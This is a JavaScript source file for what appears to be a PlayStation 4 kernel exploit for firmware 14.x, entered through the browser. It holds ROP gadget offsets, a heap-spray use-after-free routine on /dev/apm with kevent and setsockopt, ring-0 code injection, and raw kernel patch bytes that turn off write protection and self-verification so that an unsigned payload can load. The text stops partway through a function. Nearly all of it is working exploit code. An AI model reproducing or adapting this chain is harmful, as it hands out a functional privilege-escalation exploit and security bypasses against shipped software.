/*
    afterglow -- PlayStation 4 kernel exploit for firmware 14.00
    Port to the raw13 host (WebKit entry), from the Lua original.

    Copyright (C) 2026 well0nez

    This program is free software: you can redistribute it and/or modify
    it under the terms of the GNU Affero General Public License as
    published by the Free Software Foundation, either version 3 of the
    License, or (at your option) any later version.

    This program is distributed in the hope that it will be useful,
    but WITHOUT ANY WARRANTY; without even the implied warranty of
    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
    GNU Affero General Public License for more details.

    You should have received a copy of the GNU Affero General Public License
    along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

// Supplied debug.bin Afterglow variant, adapted to launch rebuilt PhantomHEN.
const REBUILT_PAYLOAD = "phantomhen.bin";
const AFTERGLOW_ATTEMPTS = 15;

import { int64 } from "./int64.js";
import { kernelDump } from "./kernel_dump.js";

const S = {
  read: 3, open: 5, close: 6, ioctl: 54, mprotect: 74, socket: 97, setsockopt: 105,
  getuid: 24, kqueue: 362, kevent: 363, mmap: 477, lseek: 478, thr_self: 432,
  getpid: 20, sysctl: 202, cpuset_getaffinity: 487,
  cpuset_setaffinity: 488, dynlib_get_list: 592, dynlib_get_info: 593,
};

const K = {
  anchor:    0x00e6c30,
  swap_rbp:  0x0a80f68,
  prison0:   0x111fa18,
  rootvnode: 0x2136e90,
};

const GADGETS = {
  pivot:  [0x0d2812, "488b67385fc3"],
  rdi:    [0x0a6bae, "5fc3"],
  rsi:    [0x095560, "5ec3"],
  rdx:    [0x04e6d2, "5ac3"],
  rcx:    [0x0943ee, "59c3"],
  store:  [0x041ceb, "488907c3"],
  load:   [0x0120b1, "488b07c3"],
  load8:  [0x057fae, "488b4008c3"],
  add:    [0x0aaf8b, "4801f8c3"],
  sub:    [0x0275b4, "4829f8c3"],
  shr:    [0x0a9ba2, "48d3e8c3"],
  shl:    [0x0a9b98, "48d3e0c3"],
  memcpy: [0x026ad0, "554889e54889f8"],
  leave:  [0x09e59d, "c9c3"],
};

const HOST = { page: 0x130000, free: 0x130730, last: 0x131000 };

const TUNE = {
  sprays: 126,
  object: 104,
  window: 0x4000,
  entries: 420,
  stride: 0x90,
  seed: 45,
  spare: 8,
  units: 15,
  batch: 60,
  ceiling: 63,
};

const PROBE_NODES = ["/dev/rng", "/dev/urandom", "/dev/random", "/dev/zero", "/dev/null"];

const PATCHSET_1402 = new Uint8Array([
  0xb9,0x82,0x00,0x00,0xc0,0x0f,0x32,0x48,0xc1,0xe2,0x20,0x89,0xc0,0x48,0x09,0xc2,
  0x48,0x8d,0x8a,0x40,0xfe,0xff,0xff,0x0f,0x20,0xc0,0x48,0x25,0xff,0xff,0xfe,0xff,
  0x0f,0x22,0xc0,0xb8,0xeb,0x04,0x00,0x00,0xbe,0xeb,0x04,0x00,0x00,0xbf,0x90,0xe9,
  0xff,0xff,0x41,0xb8,0xeb,0x00,0x00,0x00,0x66,0x89,0x81,0x43,0x7a,0x1b,0x00,0xb8,
  0xeb,0x04,0x00,0x00,0x41,0xb9,0xeb,0x00,0x00,0x00,0x41,0xba,0xeb,0x00,0x00,0x00,
  0x66,0x89,0x81,0x5c,0xcb,0x2f,0x00,0x41,0xbb,0xeb,0x00,0x00,0x00,0xb8,0x90,0xe9,
  0xff,0xff,0x66,0xc7,0x81,0xb4,0x0a,0x00,0x00,0xff,0x26,0x48,0x81,0xc2,0xf4,0x08,
  0x00,0x00,0x66,0x89,0xb1,0x53,0x7a,0x1b,0x00,0x66,0x89,0xb9,0x73,0x7a,0x1b,0x00,
  0x66,0x44,0x89,0x81,0x84,0x86,0x62,0x00,0xc6,0x81,0xcd,0x0a,0x00,0x00,0xeb,0xc6,
  0x81,0x9d,0xd7,0x2b,0x00,0xeb,0xc6,0x81,0xe1,0xd7,0x2b,0x00,0xeb,0xc6,0x81,0x5d,
  0xd8,0x2b,0x00,0xeb,0xc6,0x81,0xa1,0xd8,0x2b,0x00,0xeb,0xc6,0x81,0x4d,0xda,0x2b,
  0x00,0xeb,0xc6,0x81,0xfd,0xde,0x2b,0x00,0xeb,0xc6,0x81,0xcd,0xdf,0x2b,0x00,0xeb,
  0x66,0x44,0x89,0x89,0x6f,0x92,0x62,0x00,0xc7,0x81,0x90,0x04,0x00,0x00,0x00,0x00,
  0x00,0x00,0xc6,0x81,0xc2,0x04,0x00,0x00,0xeb,0x66,0x44,0x89,0x91,0xb9,0x04,0x00,
  0x00,0x66,0x44,0x89,0x99,0xb5,0x04,0x00,0x00,0xc6,0x81,0xc6,0x1f,0x39,0x00,0xeb,
  0x66,0x89,0x81,0x04,0x75,0x1b,0x00,0xc7,0x81,0xb8,0x7a,0x1b,0x00,0x90,0xe9,0x3c,
  0x01,0xc7,0x81,0xc0,0xe3,0x3b,0x00,0x48,0x31,0xc0,0xc3,0xc6,0x81,0xda,0xaa,0x1f,
  0x00,0x37,0xc6,0x81,0xdd,0xaa,0x1f,0x00,0x37,0xc7,0x81,0x80,0x2d,0x10,0x01,0x02,
  0x00,0x00,0x00,0x48,0x89,0x91,0x88,0x2d,0x10,0x01,0xc7,0x81,0xac,0x2d,0x10,0x01,
  0x01,0x00,0x00,0x00,0x0f,0x20,0xc0,0x48,0x0d,0x00,0x00,0x01,0x00,0x0f,0x22,0xc0,
  0x0f,0x20,0xc0,0x48,0x25,0xff,0xff,0xfe,0xff,0x0f,0x22,0xc0,0xb8,0xeb,0x48,0x00,
  0x00,0xba,0x04,0x00,0x00,0x00,0x45,0x31,0xc0,0x45,0x31,0xc9,0xbe,0x05,0x00,0x00,
  0x00,0x66,0x89,0x81,0x91,0x57,0x12,0x00,0xb8,0xeb,0x06,0x00,0x00,0xbf,0x05,0x00,
  0x00,0x00,0x66,0x89,0x81,0xd3,0x57,0x12,0x00,0x41,0xba,0x01,0x00,0x00,0x00,0x48,
  0xb8,0x41,0x83,0xbf,0xa0,0x04,0x00,0x00,0x00,0x41,0xbb,0x01,0x00,0x00,0x00,0x48,
  0x89,0x81,0xdb,0x57,0x12,0x00,0xb8,0x04,0x00,0x00,0x00,0x66,0x89,0x81,0xed,0x57,
  0x12,0x00,0xb8,0x49,0x8b,0xff,0xff,0xc7,0x81,0xe9,0x57,0x12,0x00,0x49,0x8b,0x87,
  0xd0,0xc6,0x81,0xef,0x57,0x12,0x00,0x00,0xc7,0x81,0xf6,0x57,0x12,0x00,0x49,0x8b,
  0xb7,0xb0,0x66,0x89,0x91,0xfa,0x57,0x12,0x00,0xc6,0x81,0xfc,0x57,0x12,0x00,0x00,
  0xc7,0x81,0x0e,0x58,0x12,0x00,0x49,0x8b,0x87,0x40,0x66,0x89,0xb1,0x12,0x58,0x12,
  0x00,0xc6,0x81,0x14,0x58,0x12,0x00,0x00,0xc7,0x81,0x1b,0x58,0x12,0x00,0x49,0x8b,
  0xb7,0x20,0x66,0x89,0xb9,0x1f,0x58,0x12,0x00,0xc6,0x81,0x21,0x58,0x12,0x00,0x00,
  0xc7,0x81,0x33,0x58,0x12,0x00,0x49,0x8d,0xbf,0xc0,0x66,0x44,0x89,0x81,0x37,0x58,
  0x12,0x00,0xc6,0x81,0x39,0x58,0x12,0x00,0x00,0xc7,0x81,0x3f,0x58,0x12,0x00,0x49,
  0x8d,0xbf,0xe0,0x66,0x44,0x89,0x89,0x43,0x58,0x12,0x00,0xc6,0x81,0x45,0x58,0x12,
  0x00,0x00,0xc7,0x81,0x52,0x58,0x12,0x00,0x49,0x8d,0xbf,0x00,0x66,0x44,0x89,0x91,
  0x56,0x58,0x12,0x00,0xc6,0x81,0x58,0x58,0x12,0x00,0x00,0xc7,0x81,0x5e,0x58,0x12,
  0x00,0x49,0x8d,0xbf,0x20,0x66,0x44,0x89,0x99,0x62,0x58,0x12,0x00,0xc6,0x81,0x64,
  0x58,0x12,0x00,0x00,0x66,0x89,0x81,0x6f,0x58,0x12,0x00,0xc6,0x81,0x71,0x58,0x12,
  0x00,0xff,0x0f,0x20,0xc0,0x48,0x0d,0x00,0x00,0x01,0x00,0x0f,0x22,0xc0,0x31,0xc0,
  0xc3
]);

const BOOTSTRAP =
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
  + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
  + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
  + "488991882d1001c781ac2d100101000000c681daaa1f0037c681ddaa1f00370f"
  + "20c0480d000001000f22c031c0c3";

/* This table was validated against this console's own kernel image
   (kernel_1402.bin): 15/15 expected bytes match. The vendor table this
   previously carried belongs to a different 14.02 build -- none of its
   offsets resolved on this kernel, so no PhantomHEN kernel patch had ever
   actually landed. The 4th column is the expected pristine byte string. */
const PATCHES = [
  [0x0000acd, "eb",       "bcopy",                         "76"],
  [0x02bda9d, "eb",       "bzero",                         "76"],
  [0x02bdae1, "eb",       "pagezero",                      "76"],
  [0x02bdb5d, "eb",       "memcpy",                        "76"],
  [0x02bdba1, "eb",       "pagecopy",                      "76"],
  [0x02bdd4d, "eb",       "copyin",                        "76"],
  [0x02be1fd, "eb",       "copyinstr",                     "76"],
  [0x02be2cd, "eb",       "copystr",                       "76"],
  [0x01b7c63, "eb04",     "dlsym, first check",            "0f85"],
  [0x01b7c73, "eb04",     "dlsym, second check",           "0f84"],
  [0x01b7c93, "90e9",     "dlsym, nop and jump",           "0f84"],
  [0x01b7724, "90e9",     "load_prx",                      "0f84"],
  [0x01b7cd8, "90e93c01", "dlsym, open it to every caller", "0f823901"],
  [0x0628b04, "eb00",     "self verification",             "7407"],
  [0x06293ef, "eb00",     "delayed panic on suspend",      "7541"],
];

const STATE = { ctx: null, units: {}, clones: 0, base: null, stubs: {}, batch: undefined, retry: false };

function host() {
  if (!STATE.ctx) throw new Error("afterglow: no host installed");
  return STATE.ctx;
}

function say(fmt) {
  host().mark("AG", fmt);
  try {
    /* every line goes to the host: the whitelist that used to sit here hid
       the preflight refusals, which is exactly what a failed run needs to say */
    fetch("ag_log?m=" + encodeURIComponent(fmt), { keepalive: true }).catch(function () {});
  } catch (e) {}
}

const LOW = 0x100000000;

function v(low, hi) { return new int64(low >>> 0, (hi || 0) >>> 0); }
function plus(a, n) { return n < 0 ? a.sub32(-n) : a.add32(n); }
function same(a, b) { return !!b && a.low === b.low && a.hi === b.hi; }
function inText(a) { return a.hi >= 0xffffff00 && a.low !== 0; }
function inHeap(a) { return a.hi >= 0xffff0000 && a.hi < 0xffffff00 && a.low !== 0; }
function text(a) { return "0x" + a.toString(16).padStart(16, "0"); }

function seedStubs() {
  const c = host();
  const need = new Set();
  for (const k in S) {
    const n = S[k];
    if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE.stubs[n]) need.add(n);
  }
  if (!need.size) return [];

  const base = c.libkernelBase;
  if (!base) return Array.from(need);

  const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
  for (let o = 0; o < limit && need.size; o += 16) {
    const q = c.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
    const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
    if (!need.has(n)) continue;
    STATE.stubs[n] = base.add32(o);
    need.delete(n);
  }
  return Array.from(need);
}

function stubFor(num) {
  const c = host();
  if (STATE.stubs[num]) return STATE.stubs[num];
  if (c.stubAddr && c.stubAddr.has(num)) return c.stubAddr.get(num);
  return null;
}

function sc(num) {
  const a = Array.prototype.slice.call(arguments, 1);
  const t = stubFor(num);
  if (!t) throw new Error("afterglow: no libkernel stub for syscall " + num);
  return host().callAddr(t, a);
}

function alloc(size) {
  const c = host();
  const ab = new ArrayBuffer(size);
  const u8 = new Uint8Array(ab);
  const dv = new DataView(ab);
  c.keepAlive.push(ab, u8, dv);
  return { ab: ab, u8: u8, dv: dv, at: c.bufAddr(ab) };
}

function rd4(at) { return host().p.read4(at) >>> 0; }
function rd8(at) { const r = host().p.read8(at); return v(r.low, r.hi); }
function wr1(at, b) { host().p.write1(at, b & 0xff); }
function wr4(at, n) { host().p.write4(at, n >>> 0); }
function wr8(at, q) { host().p.write8(at, q); }

function rdbuf(at, len) {
  const out = new Uint8Array(len);
  const pr = host().p;
  let i = 0;
  while (i + 8 <= len) {
    const q = pr.read8(plus(at, i));
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let k = 0; k < 4; k++) { out[i + k] = lo & 0xff; lo = lo >>> 8; }
    for (let k = 0; k < 4; k++) { out[i + 4 + k] = hi & 0xff; hi = hi >>> 8; }
    i += 8;
  }
  while (i < len) { out[i] = pr.read1(plus(at, i)) & 0xff; i++; }
  return out;
}

function wrbuf(at, bytes) {
  for (let i = 0; i < bytes.length; i++) wr1(plus(at, i), bytes[i]);
}

function unhex(s) {
  const out = new Uint8Array(s.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16);
  return out;
}

function sameBytes(a, b) {
  if (a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}

function pokeAt(buf, off, q) {
  buf.dv.setUint32(off, q.low >>> 0, true);
  buf.dv.setUint32(off + 4, q.hi >>> 0, true);
}

function wipe(buf, len) { buf.u8.fill(0, 0, len); }

function cstr(s) {
  const b = alloc(s.length + 8);
  for (let i = 0; i < s.length; i++) b.u8[i] = s.charCodeAt(i);
  b.u8[s.length] = 0;
  return b;
}

function splitNum(n) { return v(n % LOW, Math.floor(n / LOW)); }
function asQ(x) { return (typeof x === "number") ? splitNum(x) : x; }

function codeAt(pageAt, off) {
  return {
    at: plus(pageAt, off),
    n: 0,
    reset: function () { this.n = 0; return this; },
    byte: function (b) { wr1(plus(this.at, this.n), b); this.n++; return this; },
    hex: function (s) {
      const b = unhex(s);
      for (let i = 0; i < b.length; i++) this.byte(b[i]);
      return this;
    },
    dw: function (n) {
      for (let k = 0; k < 4; k++) this.byte(Math.floor(n / Math.pow(256, k)) % 256);
      return this;
    },
    qw: function (q) { return this.dw(q.low >>> 0).dw(q.hi >>> 0); },
    imm: function (bytes) {
      for (let i = 0; i < bytes.length; i++) this.byte(bytes[i]);
      return this;
    },
  };
}

function makeChain(buf, gad) {
  return {
    buf: buf, base: buf.at, n: 0, fix: [], g: gad,

    slot: function (q) { pokeAt(this.buf, this.n * 8, asQ(q)); this.n++; return this.n - 1; },
    num: function (n) { return this.slot(asQ(n)); },
    hole: function () { return this.slot(v(0, 0)); },
    where: function (i) { return plus(this.base, i * 8); },
    gad: function (name) { return this.slot(this.g[name]); },
    point: function (hole, target) { this.fix.push([hole, target]); },

    seal: function () {
      for (let i = 0; i < this.fix.length; i++) {
        pokeAt(this.buf, this.fix[i][0] * 8, this.where(this.fix[i][1]));
      }
      this.gad("leave");
    },

    rdi: function (n) { this.gad("rdi"); return this.num(n); },
    rsi: function (n) { this.gad("rsi"); return this.num(n); },
    rdx: function (n) { this.gad("rdx"); return this.num(n); },

    follow: function (off) {
      const d = off - 8;
      if (d >= 0) { this.rdi(d); this.gad("add"); } else { this.rdi(-d); this.gad("sub"); }
      this.gad("load8");
    },

    save_rax: function (at) { this.rdi(at); this.gad("store"); },
    load_rax: function (at) { this.rdi(at); this.gad("load"); },

    grab: function (dst, len) {
      this.gad("rdi"); const h = this.hole();
      this.gad("store");
      this.gad("rsi"); const s = this.hole();
      this.point(h, s);
      this.rdx(len); this.rdi(dst); this.gad("memcpy");
      return s;
    },

    put: function (dst, src, len) {
      this.gad("rdi"); this.slot(dst);
      this.rsi(src); this.rdx(len); this.gad("memcpy");
    },
  };
}

function shooter(gad) {
  const s = {
    g: gad, fired: 0, sprayed: 0, devs: [], queues: [],
    sockaddr: alloc(16),
  };
  const bs = [16, 2, 0x04, 0xD2, 0x0a, 0, 0, 1];
  for (let i = 0; i < bs.length; i++) s.sockaddr.u8[i] = bs[i];

  s.hold = function (path) {
    const fd = sc(S.open, cstr(path).at, 0).i32;
    if (fd >= 0) this.devs.push(fd);
    return fd;
  };

  s.take = function (build, room) {

    this.why = null;
    if (this.hold("/dev/apm") < 0) {
      this.why = "the clone node refused to open, errno " + host().errno();
      return null;
    }

    let unit = -1, watched = -1;
    const refused = [];
    for (let u = TUNE.ceiling; u >= 0; u--) {
      if (STATE.units[u]) continue;
      const fd = this.hold("/dev/apm" + u);
      if (fd >= 0) { unit = u; watched = fd; break; }
      if (refused.length < 4) refused.push(u + ":e" + host().errno());
    }
    if (unit < 0) {
      this.why = "no apm unit among 0.." + TUNE.ceiling
                 + " (" + Object.keys(STATE.units).length + " spent, refusals "
                 + refused.join(" ") + ")";
      return null;
    }
    STATE.units[unit] = true;
    this.fired++;

    const doomed = sc(S.open, cstr("/dev/apm" + unit).at, 0).i32;
    if (doomed < 0) {
      this.why = "second open of /dev/apm" + unit + " refused, errno " + host().errno();
      return null;
    }

    const q = sc(S.kqueue).i32;
    this.queues.push(q);
    const ev = alloc(32);
    const arm = function () {
      ev.dv.setUint32(0, watched >>> 0, true);
      ev.dv.setUint32(4, 0, true);
      ev.dv.setUint16(8, 0xFFFF, true);
      ev.dv.setUint16(10, 0x0001, true);
      ev.dv.setUint32(12, 0, true);
      ev.u8.fill(0, 16, 32);
      return sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    };
    const armed = arm();
    if (armed !== 0) {
      this.why = "kevent would not arm on unit " + unit + ", rv=" + armed
                 + " errno " + host().errno();
      return null;
    }

    const rop = alloc(room || 0x400);
    const frame = alloc(0x100);
    wipe(frame, 0x100);
    const c = makeChain(rop, this.g);
    c.num(0);
    build(c);
    c.seal();
    pokeAt(frame, 0x38, rop.at);

    const body = alloc(TUNE.object);
    wipe(body, TUNE.object);
    pokeAt(body, 0x38, this.g.pivot);
    pokeAt(body, 0x58, frame.at);

    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    req.dv.setUint32(4, 0, true);
    pokeAt(req, 8, this.sockaddr.at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);

    const want = TUNE.seed;
    for (let i = 0; i < want; i++) {
      if (this.hold("/dev/apm") < 0) break;
      STATE.clones++;
    }

    const socks = [];
    for (let i = 0; i < TUNE.sprays; i++) {
      const fd = sc(S.socket, 2, 2, 0).i32;
      if (fd < 0) break;
      socks.push(fd);
    }

    const hh = host();
    const stub = stubFor(S.setsockopt);

    if (STATE.batch === undefined && hh.prepareMany && stub) {
      STATE.batch = 0;
      for (let n = TUNE.sprays; n >= 8; n = Math.floor(n * 3 / 4)) {
        try {
          const probeCalls = [];
          for (let i = 0; i < n; i++) probeCalls.push([stub, [0, 17, 128, req.at, 40]]);
          hh.prepareMany(probeCalls);
          STATE.batch = n; break;
        } catch (e) {  }
      }
      say("    rop stack takes " + STATE.batch + " calls per entry");
    }
    const batch = (hh.prepareMany && hh.runPrepared && stub) ? (STATE.batch || 0) : 0;
    const fertig = [];
    if (batch) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      for (let i = 0; i < calls.length; i += batch) {
        fertig.push(hh.prepareMany(calls.slice(i, i + batch)));
      }

      hh.runPrepared(hh.prepareMany([[stubFor(S.getuid), []]]));
    }

    const t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
    sc(S.close, doomed);
    if (batch) {
      for (let i = 0; i < fertig.length; i++) hh.runPrepared(fertig[i]);
    } else {
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
    }
    const t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
    this.window = t1 - t0;
    this.batched = batch;

    for (let i = 0; i < TUNE.spare; i++) this.hold("/dev/apm");

    this.sprayed = socks.length;
    const r = arm();

    for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
    say("    window " + this.window.toFixed(2) + " ms for " + socks.length
        + " setsockopt in " + (this.batched ? fertig.length : socks.length) + " entries");
    return r;
  };

  return s;
}

function ran(r) { return r !== null && r === -1; }

function qAt(buf, off) {
  return v(buf.dv.getUint32(off, true), buf.dv.getUint32(off + 4, true));
}

const GATE = 0x0a0, BODY = 0x0c0, OUT = 0x400, FLAG = 0x420, STAGE = 0x440;
const STAGE_MAX = 0x400;
const SIGIL = 0x600D600D;

function openRing0(roomAt) {
  const r = { at: roomAt, body: codeAt(roomAt, BODY) };
  codeAt(roomAt, GATE).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");

  r.begin = function () { return this.body.reset(); };

  r.run = function () {
    this.body.hex("48b8").qw(plus(this.at, FLAG)).hex("c700").dw(SIGIL).hex("31c0").hex("c3");
    wr4(plus(this.at, FLAG), 0);
    host().callAddr(plus(this.at, GATE), [11, plus(this.at, BODY)]);
    return (rd4(plus(this.at, FLAG)) >>> 0) === (SIGIL >>> 0);
  };

  r.out = function () { return rd8(plus(this.at, OUT)); };

  r.thread = function () {
    this.begin().hex("48ba").qw(plus(this.at, OUT)).hex("48893a");
    return this.run() ? this.out() : null;
  };

  r.base = function () {
    const c = this.begin();
    c.hex("b9").dw(0xc0000082).hex("0f32");
    c.hex("48c1e220").hex("89c0").hex("4809c2");
    c.hex("48b8").qw(plus(this.at, OUT)).hex("488910");
    return this.run() ? plus(this.out(), -0x1c0) : null;
  };

  r.copy = function (dst, src, len, guarded) {
    const c = this.begin();
    if (guarded) c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    c.hex("48bf").qw(dst);
    c.hex("48be").qw(src);
    c.hex("48b9").qw(splitNum(len));
    c.hex("fc").hex("f3a4");
    if (guarded) c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  r.apply = function (base, list) {
    const c = this.begin();
    c.hex("48b9").qw(base);
    c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    for (let i = 0; i < list.length; i++) {
      const bytes = unhex(list[i][1]);
      if (bytes.length === 1) c.hex("c681");
      else if (bytes.length === 2) c.hex("66c781");
      else c.hex("c781");
      c.dw(list[i][0]).imm(bytes);
    }
    c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  r.read = function (at, len) {
    len = len || 8;
    if (!this.copy(plus(this.at, STAGE), at, len, false)) return null;
    return rdbuf(plus(this.at, STAGE), len);
  };

  r.read_v = function (at) {
    const s = this.read(at, 8);
    if (!s) return null;
    let lo = 0, hi = 0;
    for (let i = 3; i >= 0; i--) lo = lo * 256 + s[i];
    for (let i = 7; i >= 4; i--) hi = hi * 256 + s[i];
    return v(lo, hi);
  };

  r.write = function (at, bytes) {
    wrbuf(plus(this.at, STAGE), bytes);
    return this.copy(at, plus(this.at, STAGE), bytes.length, true);
  };

  r.write_v = function (at, q) {
    const b = new Uint8Array(8);
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let i = 0; i < 4; i++) { b[i] = lo % 256; lo = Math.floor(lo / 256); }
    for (let i = 4; i < 8; i++) { b[i] = hi % 256; hi = Math.floor(hi / 256); }
    return this.write(at, b);
  };

  return r;
}

function isZero(q) { return !q || ((q.low >>> 0) === 0 && (q.hi >>> 0) === 0); }

let MAPS = null;

function findLibByShape() {
  const r = { base: null, entries: 0, big: 0, first: [], note: null };
  MAPS = [];
  const pid = sc(S.getpid).i32;
  const mib = alloc(16);
  mib.dv.setInt32(0, 1, true); mib.dv.setInt32(4, 14, true);
  mib.dv.setInt32(8, 32, true); mib.dv.setInt32(12, pid, true);
  const len = alloc(8);
  len.dv.setUint32(0, 0, true); len.dv.setUint32(4, 0, true);
  let rv = sc(S.sysctl, mib.at, 4, 0, len.at, 0, 0).i32;
  let need = len.dv.getUint32(0, true);
  if (rv !== 0 || !need) { r.note = "vmmap sizing rv=" + rv; return r; }
  const buf = alloc(need + 0x8000);
  len.dv.setUint32(0, need + 0x8000, true); len.dv.setUint32(4, 0, true);
  rv = sc(S.sysctl, mib.at, 4, buf.at, len.at, 0, 0).i32;
  const used = Math.min(len.dv.getUint32(0, true), buf.u8.length);
  if (rv !== 0 || !used) { r.note = "vmmap read rv=" + rv; return r; }

  const span = HOST.last;
  const cand = [];
  let off = 0;
  while (off + 8 <= used) {
    const size = buf.dv.getInt32(off, true);
    if (size <= 0 || off + size > used) break;
    r.entries++;
    const start = qAt(buf, off + 8), stop = qAt(buf, off + 16);
    MAPS.push([start, stop]);
    if (r.first.length < 4) r.first.push(text(start) + "-" + text(stop));
    const bytes = (stop.hi - start.hi) * LOW + (stop.low - start.low);
    if (start.hi > 0 && (start.low & 0x3fff) === 0 && bytes >= span) {
      cand.push(start); r.big++;
    }
    off += size;
  }

  const probes = [GADGETS.pivot, GADGETS.memcpy];
  for (let i = 0; i < cand.length; i++) {
    let all = true;
    for (let k = 0; k < probes.length && all; k++) {
      const want = unhex(probes[k][1]);
      if (!sameBytes(rdbuf(plus(cand[i], probes[k][0]), want.length), want)) all = false;
    }
    if (all) { r.base = cand[i]; return r; }
  }
  r.note = "no mapping carries the gadget shape (" + r.big + " of " + r.entries + " long enough)";
  return r;
}

function findLib(name) {
  const r = { base: null, rv: null, count: 0, seen: [], note: null };
  const list = alloc(4 * 0x300), count = alloc(8);
  count.dv.setUint32(0, 0, true); count.dv.setUint32(4, 0, true);
  r.rv = sc(S.dynlib_get_list, list.at, 0x300, count.at).i32;
  r.count = count.dv.getUint32(0, true);
  if (r.rv !== 0) { r.note = "dynlib_get_list rv=" + r.rv; return r; }
  if (!r.count) { r.note = "the module list came back empty"; return r; }

  const info = alloc(0x160);
  for (let i = 0; i < r.count; i++) {
    info.u8.fill(0);
    info.dv.setUint32(0, 0x160, true);
    const rv = sc(S.dynlib_get_info, list.dv.getUint32(i * 4, true), info.at).i32;
    if (rv !== 0) continue;
    let nm = "";
    for (let k = 8; k < 0x100 && info.u8[k] !== 0; k++) nm += String.fromCharCode(info.u8[k]);
    if (r.seen.length < 6) r.seen.push(nm);
    if (nm === name) {
      let b = qAt(info, 0x108);
      if (!isZero(b)) { r.base = b; r.at = "0x108"; return r; }

      const cand = [];
      for (let o = 8; o + 8 <= 0x160; o += 8) {
        const q = qAt(info, o);
        if (isZero(q)) continue;
        if (q.hi > 0x40) continue;
        if ((q.low & 0x3fff) !== 0) continue;
        cand.push("+0x" + o.toString(16) + "=" + text(q));
        if (r.base === null) { r.base = q; r.at = "+0x" + o.toString(16); }
      }
      r.note = cand.length
        ? ("base not at +0x108; grid aligned candidates: " + cand.join(" "))
        : "found " + name + " but no plausible base anywhere in the info struct";
      return r;
    }
  }
  r.note = name + " is not among the " + r.count + " modules";
  return r;
}

function pinCore() {
  const mask = alloc(16);
  mask.u8.fill(0);
  let rv = sc(S.cpuset_getaffinity, 3, 1, -1, 16, mask.at).i32;
  if (rv !== 0) return { ok: false, note: "getaffinity rv=" + rv };

  let core = -1, allowed = [];
  for (let b = 0; b < 128; b++) {
    if ((mask.u8[b >> 3] >> (b & 7)) & 1) { if (core < 0) core = b; allowed.push(b); }
  }
  if (core < 0) return { ok: false, note: "no core in the mask" };

  mask.u8.fill(0);
  mask.u8[core >> 3] = 1 << (core & 7);
  rv = sc(S.cpuset_setaffinity, 3, 1, -1, 16, mask.at).i32;
  return { ok: rv === 0, core: core, allowed: allowed.join(","), note: "setaffinity rv=" + rv };
}

async function fetchBytes(url, tag) {
  let timer = null;
  const controller = typeof AbortController === "function" ? new AbortController() : null;
  try {
    const request = (async function () {
      const options = { cache: "no-store" };
      if (controller) options.signal = controller.signal;
      const r = await fetch(url + (url.indexOf("?") < 0 ? "?" : "&") + "_=" + Date.now(), options);
      if (!r.ok) { say("[" + tag + "] " + url + " HTTP " + r.status); return null; }
      return new Uint8Array(await r.arrayBuffer());
    })();
    const timeout = new Promise(function (resolve) {
      timer = setTimeout(function () {
        if (controller) controller.abort();
        say("[" + tag + "] " + url + " timed out");
        resolve(null);
      }, 15000);
    });
    return await Promise.race([request, timeout]);
  } catch (e) {
    say("[" + tag + "] " + url + " unreachable: " + (e && e.message));
    return null;
  } finally {
    if (timer !== null) clearTimeout(timer);
  }
}

function runPatchSet(room) {
  if (!room) { say("[p] Kernel gate address missing"); return false; }
  const pset = PATCHSET_1402;
  if (pset[pset.length - 1] !== 0xc3 || pset.length + 24 > OUT - BODY) {
    say("[p] 14.02 patchset does not fit in the gate body");
    return false;
  }
  const code = codeAt(room, BODY).imm(pset.subarray(0, pset.length - 1));
  code.hex("48b8").qw(plus(room, FLAG)).hex("c700").dw(SIGIL).hex("31c0").hex("c3");
  wr4(plus(room, FLAG), 0);
  host().callAddr(plus(room, GATE), [11, plus(room, BODY)]);
  if (rd4(plus(room, FLAG)) !== (SIGIL >>> 0)) {
    say("[p] 14.02 kernel patchset call failed");
    return false;
  }
  say("[p] 14.02 kernel patchset applied");
  return true;
}

function isPhantomHEN(blob) {
  if (!blob || blob.length !== 0x48f18 || blob[0] !== 0xe9) return false;
  const d = new DataView(blob.buffer, blob.byteOffset, blob.byteLength);
  return d.getUint32(0x47a00, true) === 0x314e4853;
}

function configurePhantomHEN(blob) {
  const image = new Uint8Array(blob);
  const d = new DataView(image.buffer);
  const params = host().params;
  if (d.getUint16(0x47754, true) !== 1402 ||
      d.getUint16(0x47a04, true) !== 1 || d.getUint16(0x47a06, true) !== 32)
    throw new Error("Unsupported PhantomHEN configuration");
  const compressed = d.getUint32(0x4706c, true);
  const elfSize = d.getUint32(0x47a10, true);
  if (compressed < 6 || compressed > 0x40800 || !elfSize || elfSize > 0x100000)
    throw new Error("PhantomHEN image sizes are invalid");
  // Honor the binary's startup configuration. The default includes the
  // shell patches needed by Debug Settings and starts the native menu.
  let flags = d.getUint32(0x47a08, true);
  const profiles = { full: 0x7f, minimal: 0x30, debug: 0x32 };
